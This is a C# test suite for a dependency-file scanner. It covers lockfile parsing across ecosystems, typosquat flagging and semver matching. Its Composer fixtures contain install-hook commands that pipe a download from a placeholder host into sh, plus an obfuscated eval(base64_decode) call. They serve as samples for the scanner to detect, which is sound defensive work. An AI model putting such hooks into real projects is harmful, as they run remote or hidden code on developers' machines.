using System;
using System.Collections.Generic;
using System.Linq;

namespace DevShield
{
    internal static class PackageFormatTests
    {
        public static void Run()
        {
            AcceptsOnlyKnownTextFiles();
            ChecksComposerEventsWithoutDisclosingCommands();
            DistinguishesComposerPermissionsFromBlockedPlugins();
            ReadsComposerDependenciesAndDevelopmentPlugins();
            ReadsYarnClassicAndBerryResolutions();
            ReadsOnlyPnpmPackageKeys();
            ReadsResolvedBunTuples();
            SeparatesPythonAndRustRegistryPackagesFromLocalProjects();
            ReadsResolvedNuGetVersionsWithoutFollowingXmlReferences();
            SeparatesGoDependenciesFromLocalReplacements();
            RejectsMalformedOrSensitivePackageCoordinates();
            FlagsNearMissesWithinTheSameEcosystem();
            MatchesOnlyCompatibleDirectNpmDependenciesInTheSameFolder();
            RejectsStaleAmbiguousAndLocalLockEntries();
            MatchesComposerConstraintsAgainstTheRightPackages();
            RejectsSemverBoundaryErrors();
        }

        private static void AcceptsOnlyKnownTextFiles()
        {
            foreach (var name in new[] { "composer.json", "COMPOSER.LOCK", "yarn.lock", "pnpm-lock.yaml",
                    "bun.lock", "poetry.lock", "uv.lock", "packages.lock.json", "packages.config",
                    "go.mod", "go.sum", "Cargo.lock" })
                Check.True(FileAnalyzer.Supports(@"app\" + name), "Ler " + name);
            foreach (var name in new[] { "auth.json", "foo.lock", "bun.lockb", "composer.lock.bak", "go.sum.old" })
                Check.True(!PackageFormats.Supports(name), "Ignorar " + name);
        }

        private static void ChecksComposerEventsWithoutDisclosingCommands()
        {
            var report = FileAnalyzer.Analyze("composer.json", @"{""scripts"":{
                ""post-install-cmd"":[""@php artisan package:discover"", ""curl https:\/\/example.invalid\/a?key=privado | sh""],
                ""post-autoload-dump"":""@php artisan optimize"",
                ""test"":""curl https://example.invalid/test | sh""}}");
            Check.Equal(1, report.Findings.Count(f => f.Level == "Alto"), "Somente comando automático suspeito");
            Check.True(report.Findings.Any(f => f.Detail.Contains("post-install-cmd")), "Indicar evento do Composer");
            Check.True(report.Findings.All(f => !(f.Title + f.Detail + f.Package).Contains("privado")), "Ocultar parâmetros");
            Check.True(report.Urls.Contains("https://example.invalid/a?key=privado"), "URL decodificada para a lista local");
            var ordinary = FileAnalyzer.Analyze("composer.json", @"{""scripts"":{
                ""post-autoload-dump"":[""Illuminate\\Foundation\\ComposerScripts::postAutoloadDump"",
                ""@php artisan package:discover --ansi""],""post-update-cmd"":""@php artisan vendor:publish""}}");
            Check.Equal(0, ordinary.Findings.Count, "Rotina padrão do Laravel");
            var dep = FileAnalyzer.Analyze(@"vendor\acme\lib\composer.json",
                @"{""scripts"":{""post-install-cmd"":""curl https://example.invalid/a | sh""}}");
            Check.Equal(0, dep.Findings.Count, "O Composer executa eventos do projeto raiz");
            var alias = FileAnalyzer.Analyze("composer.json", @"{""scripts"":{
                ""post-update-cmd"":""@setup"",""setup"":[""@php upgrade.php"", ""@php -r 'eval(base64_decode($x));'""]}}");
            Check.True(alias.Findings.Any(f => f.Area == Protection.Composer && f.Level == "Alto"),
                "Verificar script PHP referenciado indiretamente");
            Check.True(alias.Scripts.Contains("upgrade.php"), "Rastrear comando externo do Composer");
        }

        private static void DistinguishesComposerPermissionsFromBlockedPlugins()
        {
            var enabled = FileAnalyzer.Analyze("composer.json", @"{""config"":{""allow-plugins"":{
                ""acme/tool"":true,""other/plugin"":false}}}");
            Check.True(enabled.Findings.Any(f => f.Level == "Revisar" && f.Package == "acme/tool"), "Plugin autorizado");
            Check.Equal(1, enabled.Findings.Count, "Ignorar plugin bloqueado");
            foreach (var value in new[] { "true", @"{""*"":true}", @"{""acme/*"":true}" })
                Check.True(FileAnalyzer.Analyze("composer.json", @"{""config"":{""allow-plugins"":" + value + "}}")
                    .Findings.Any(f => f.Title.Contains("plugin")), "Permissão ampla para plugins");
        }

        private static void ReadsComposerDependenciesAndDevelopmentPlugins()
        {
            var manifest = FileAnalyzer.Analyze("composer.json", @"{
                ""name"":""local/app"",""version"":""1.0.0"",
                ""require"":{""php"":""8.2.0"",""ext-json"":""*"",""laravel/framework"":""^12.0""},
                ""require-dev"":{""pestphp/pest"":""3.1.0""}}");
            Check.Equal("Packagist/pestphp/pest@3.1.0", manifest.Packages.Single().Key, "Somente dependência fixa");
            Check.Equal(1, manifest.Unresolved, "Ignorar requisitos de plataforma");
            var report = FileAnalyzer.Analyze("composer.lock", @"{
                ""packages"":[{""name"":""laravel/framework"",""version"":""v12.2.0""}],
                ""packages-dev"":[{""name"":""acme/tool"",""version"":""1.1.0"",""type"":""composer-plugin""},
                {""name"":""acme/main"",""version"":""dev-main""}]}");
            Check.True(report.Packages.Any(p => p.Key == "Packagist/laravel/framework@12.2.0"), "Normalizar tag PHP");
            Check.Equal(2, report.Packages.Count, "Ignorar branch de desenvolvimento");
            Check.True(report.Findings.Any(f => f.Level == "Revisar" && f.Package.Contains("acme/tool")), "Plugin no lock");
        }

        private static void ReadsYarnClassicAndBerryResolutions()
        {
            var report = FileAnalyzer.Analyze("yarn.lock", @"# yarn lockfile v1
foo@^1, foo@~1.2:
  version ""1.2.3""
  dependencies:
    version ""9.8.7""
""@org/lib@npm:^3"":
  version: 3.1.0
  resolution: ""@org/lib@npm:3.1.0""
""alias@npm:original@^2"":
  version: 2.1.0
  resolution: ""original@npm:2.1.0""
""private@workspace:."":
  version: 0.0.0-use.local
  resolution: ""private@workspace:.""");
            Check.True(report.Packages.Any(p => p.Key == "npm/foo@1.2.3"), "Yarn Classic");
            Check.True(report.Packages.Any(p => p.Key == "npm/@org/lib@3.1.0"), "Yarn Berry");
            Check.True(report.Packages.Any(p => p.Key == "npm/original@2.1.0"), "Resolver nome de alias");
            Check.Equal(3, report.Packages.Count, "Ignorar workspace e subcampos");
        }

        private static void ReadsOnlyPnpmPackageKeys()
        {
            var report = FileAnalyzer.Analyze("pnpm-lock.yaml", @"lockfileVersion: '9.0'
packages:
  '@scope/name@1.2.3':
    resolution: {integrity: sha512-x}
  /other@1.5.4(peer@3.0.0):
    dependencies:
      fake@1.1.1: 1.1.1
  /legacy/1.0.2: {}
snapshots:
  ignored@3.4.5: {}");
            Check.True(report.Packages.Any(p => p.Key == "npm/@scope/name@1.2.3"), "Escopo pnpm");
            Check.True(report.Packages.Any(p => p.Key == "npm/other@1.5.4"), "Sufixo de pares do pnpm");
            Check.True(report.Packages.Any(p => p.Key == "npm/legacy@1.0.2"), "Lock antigo do pnpm");
            Check.Equal(3, report.Packages.Count, "Não duplicar snapshots");
        }

        private static void ReadsResolvedBunTuples()
        {
            var report = FileAnalyzer.Analyze("bun.lock", @"{
                ""workspaces"": {"""": {""name"": ""private"", ""version"": ""8.1.1""}},
                ""packages"": {
                    ""alias"": [""@org/lib@2.3.4"", """", {}, ""sha512-foo""],
                    ""work"": [""work@workspace:."" , {}],
                },
            }");
            Check.Equal("npm/@org/lib@2.3.4", report.Packages.Single().Key, "Tupla Bun com vírgula final");
        }

        private static void SeparatesPythonAndRustRegistryPackagesFromLocalProjects()
        {
            foreach (var file in new[] { "poetry.lock", "uv.lock" })
            {
                var report = FileAnalyzer.Analyze(file, @"[[package]]
name = ""Flask_Cors""
version = ""5.0.0""
[package.dependencies]
version = ""6.0.0""
[[package]]
name = ""my-project""
version = ""1.0.0""
source = { editable = ""."" }
[[package]]
name = ""my-repo""
version = ""2.0.0""
[package.source]
type = ""git""");
                Check.Equal("PyPI/flask-cors@5.0.0", report.Packages.Single().Key, "Origem e normalização em " + file);
            }
            var cargo = FileAnalyzer.Analyze("Cargo.lock", @"version = 4
[[package]]
name = ""my-project""
version = ""1.0.0""
[[package]]
name = ""serde""
version = ""1.0.218""
source = ""registry+https://github.com/rust-lang/crates.io-index""");
            Check.Equal("crates.io/serde@1.0.218", cargo.Packages.Single().Key, "Ignorar raiz local do Cargo");
        }

        private static void ReadsResolvedNuGetVersionsWithoutFollowingXmlReferences()
        {
            var result = FileAnalyzer.Analyze("packages.lock.json", @"{""dependencies"":{
                ""net8.0"":{""Private"":{""type"":""Project"",""resolved"":""1.0.1""},
                ""Newtonsoft.Json"":{""type"":""Direct"",""requested"":""[12.0.0, )"",""resolved"":""13.0.3""}},
                ""net9.0"":{""Newtonsoft.Json"":{""type"":""Transitive"",""resolved"":""13.0.3""}}}}");
            Check.Equal("NuGet/Newtonsoft.Json@13.0.3", result.Packages.Single().Key, "Pacote único no NuGet");
            var config = FileAnalyzer.Analyze("packages.config", "<packages><package version='2.3.4' id='Acme.Tools'/></packages>");
            Check.Equal("NuGet/Acme.Tools@2.3.4", config.Packages.Single().Key, "Pacote NuGet legado");
            var dtd = FileAnalyzer.Analyze("packages.config",
                "<!DOCTYPE packages [<!ENTITY id 'private'>]><packages><package id='&id;' version='1.0.0'/></packages>");
            Check.True(dtd.Warning.Length > 0 && dtd.Packages.Count == 0, "Recusar DTD");
        }

        private static void SeparatesGoDependenciesFromLocalReplacements()
        {
            var report = FileAnalyzer.Analyze("go.mod", @"module github.com/example/private
require github.com/owner/one v1.0.0
require (
  github.com/owner/two v1.2.3 // indirect
  github.com/owner/local v1.2.3
)
replace github.com/owner/local => ../local");
            Check.Equal(2, report.Packages.Count, "Excluir módulo substituído por caminho local");
            Check.True(report.Packages.Any(p => p.Key == "Go/github.com/owner/two@1.2.3"), "Go indireto");
            var sums = FileAnalyzer.Analyze("go.sum", "golang.org/x/text v0.22.0 h1:abcd=\n" +
                "golang.org/x/text v0.22.0/go.mod h1:def=\ngolang.org/x/text v0.10.0/go.mod h1:efg=");
            Check.Equal("Go/golang.org/x/text@0.22.0", sums.Packages.Single().Key, "Ignorar hashes só do go.mod");
        }

        private static void RejectsMalformedOrSensitivePackageCoordinates()
        {
            foreach (var name in new[] { "composer.json", "composer.lock", "packages.lock.json", "bun.lock",
                    "yarn.lock", "uv.lock", "poetry.lock", "pnpm-lock.yaml", "Cargo.lock", "go.sum", "go.mod" })
            {
                var report = FileAnalyzer.Analyze(name, "{broken-secret");
                Check.True(report.Warning.Length > 0 && !report.Warning.Contains("secret"), "Cobertura parcial em " + name);
            }
            Check.Equal(0, FileAnalyzer.Analyze("composer.lock", @"{""packages"":[
                {""name"":""a/b?secret"",""version"":""1.1.1""},{""name"":""a/b"",""version"":""1.2.3?secret""}]}")
                .Packages.Count, "Coordenadas PHP inválidas");
            Check.Equal(0, FileAnalyzer.Analyze("go.sum", "https://private.invalid/pkg v1.0.0 h1:abc=")
                .Packages.Count, "URL não pode virar módulo");
            Check.Equal(0, FileAnalyzer.Analyze("poetry.lock", "[[package]]\nname='foo'\nname='bar'\nversion='1.2.3'")
                .Packages.Count, "Registro ambíguo");
        }

        private static void FlagsNearMissesWithinTheSameEcosystem()
        {
            var npm = FileAnalyzer.Analyze("package.json", @"{""dependencies"":{
                ""lodahs"":""1.0.0"",""expresss"":""2.1.0"",""express"":""2.0.0"",
                ""@org/lodahs"":""1.0.0"",""requsets"":""1.0.0"",""lodash-es"":""1.0.0"",""preact"":""10.0.0""}}");
            Check.Equal(2, npm.Findings.Count, "Evitar alertas entre ecossistemas ou escopos diferentes");
            Check.True(npm.Findings.Any(f => f.Level == "Revisar" && f.Package.Contains("lodahs")
                && f.Detail.Contains("lodash")), "Mostrar grafia parecida sem afirmar que é malware");
            var py = FileAnalyzer.Analyze("requirements.txt", "requsets==1.0.0\nrequests==1.0.0");
            Check.True(py.Findings.Any(f => f.Detail.Contains("requests")), "Conferir transposição em nome PyPI");
            var range = FileAnalyzer.Analyze("package.json", @"{""dependencies"":{""lodahs"":""^3""}}");
            Check.True(range.Findings.Any(f => f.Area == Protection.Typos) && range.Packages.Count == 0,
                "Revisar o nome sem consultar a versão aberta");
        }

        private static void MatchesOnlyCompatibleDirectNpmDependenciesInTheSameFolder()
        {
            const string path = @"D:\app\package.json";
            var manifest = FileAnalyzer.Analyze(path, @"{""dependencies"":{
                ""@org/one"":""^1.2.3"",""two"":""~2.3.0"",""three"":""^0.3.2"",""local"":""file:../local""}}");
            var locked = FileAnalyzer.Analyze("package-lock.json", @"{""packages"":{
                """":{""dependencies"":{""@org/one"":""^1.2.3"",""two"":""~2.3.0"",""three"":""^0.3.2""}},
                ""node_modules/@org/one"":{""version"":""1.3.0""},
                ""node_modules/two"":{""version"":""2.3.4""},
                ""node_modules/two/node_modules/three"":{""version"":""0.3.2""},
                ""node_modules/local"":{""version"":""1.0.0""}}}");
            var files = new Dictionary<string, FileReport> { { @"D:\other\package-lock.json", locked } };
            Check.Equal(4, LockedDeclarations.Unresolved(path, manifest, files), "Não misturar projetos");
            files.Add(@"D:\app\package-lock.json", locked);
            Check.Equal(2, LockedDeclarations.Unresolved(path, manifest, files), "Só duas declarações diretas confirmadas");
            Check.Equal(4, manifest.Unresolved, "O cálculo deve ser reversível ao excluir o lock");
            files.Add(@"D:\app\npm-shrinkwrap.json", FileAnalyzer.Analyze("npm-shrinkwrap.json",
                @"{""dependencies"":{""three"":{""version"":""0.3.3""}}}"));
            Check.Equal(3, LockedDeclarations.Unresolved(path, manifest, files), "Precedência do shrinkwrap");
        }

        private static void RejectsStaleAmbiguousAndLocalLockEntries()
        {
            var manifest = FileAnalyzer.Analyze("package.json", @"{""dependencies"":{""one"":""^1""}}");
            foreach (var entries in new[] {
                @""""":{""dependencies"":{""one"":""^1.2""}},""node_modules/one"":{""version"":""1.3.0""}",
                @"""node_modules/one"":{""version"":""1.3.0"",""name"":""other""}",
                @"""node_modules/other"":{""version"":""1.3.0"",""name"":""one""}",
                @"""node_modules/one"":{""version"":""1.3.0"",""link"":true}",
                @"""node_modules/one"":{""version"":""1.3.0"",""resolved"":""file:../one""}",
                @"""node_modules/one"":{""version"":""1.3.0""},""node_modules/other"":1"
            })
            {
                var locked = FileAnalyzer.Analyze("package-lock.json", @"{""packages"":{" + entries + "}}");
                var files = new Dictionary<string, FileReport> { { "package-lock.json", locked } };
                Check.Equal(1, LockedDeclarations.Unresolved("package.json", manifest, files), "Lock npm ambíguo ou desatualizado");
            }
        }

        private static void MatchesComposerConstraintsAgainstTheRightPackages()
        {
            var manifest = FileAnalyzer.Analyze("composer.json", @"{
                ""require"":{""laravel/framework"":""^12.0"",""acme/other"":""~2.1"",""acme/dev-only"":""*""},
                ""require-dev"":{""phpunit/phpunit"":""^11"",""acme/conflict"":""^1""}}");
            var locked = FileAnalyzer.Analyze("composer.lock", @"{
                ""packages"":[{""name"":""laravel/framework"",""version"":""v12.1.1""},
                    {""name"":""acme/other"",""version"":""2.5.0""}],
                ""packages-dev"":[{""name"":""phpunit/phpunit"",""version"":""11.1.1""},
                    {""name"":""acme/dev-only"",""version"":""1.2.0""},
                    {""name"":""acme/conflict"",""version"":""1.2.0""},
                    {""name"":""acme/conflict"",""version"":""1.3.0""}]}");
            var files = new Dictionary<string, FileReport> { { "composer.lock", locked } };
            Check.Equal(2, LockedDeclarations.Unresolved("composer.json", manifest, files),
                "Não aceitar conflito ou pacote exclusivo de testes em produção");
        }

        private static void RejectsSemverBoundaryErrors()
        {
            var manifest = FileAnalyzer.Analyze("package.json", @"{""dependencies"":{
                ""a"":""^1.2.0"",""b"":""^0.2.0"",""c"":""^0.0.2"",""d"":""~1.2"",""e"":""^2.1.0"",
                ""f"":""*"",""g"":""latest"",""h"":""^1.0.0 || ^2"",""i"":""1.x"",""j"":""2.4""}}");
            var locked = FileAnalyzer.Analyze("package-lock.json", @"{""dependencies"":{
                ""a"":{""version"":""2.0.0""},""b"":{""version"":""0.3.1""},""c"":{""version"":""0.0.3""},
                ""d"":{""version"":""1.3.0""},""e"":{""version"":""2.0.9""},""f"":{""version"":""1.2.3-beta""},
                ""g"":{""version"":""1.0.0""},""h"":{""version"":""1.0.0""},""i"":{""version"":""1.4.0""},
                ""j"":{""version"":""2.4.1""}}}");
            var files = new Dictionary<string, FileReport> { { "package-lock.json", locked } };
            Check.Equal(8, LockedDeclarations.Unresolved("package.json", manifest, files),
                "Descontar apenas o curinga e a versão parcial compatíveis");
        }
    }
}
